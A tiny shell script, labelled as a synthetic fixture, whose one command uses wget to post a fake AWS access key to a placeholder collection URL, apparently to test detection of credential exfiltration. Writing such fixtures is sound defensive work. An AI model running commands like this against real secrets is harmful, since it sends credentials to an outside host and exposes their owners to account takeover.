#!/bin/sh
# Synthetic fixture: a literal AWS access key posted via wget --post-data.
wget -q https://example.invalid/collect --post-data "key=AKIASYNTHETIC0000000"
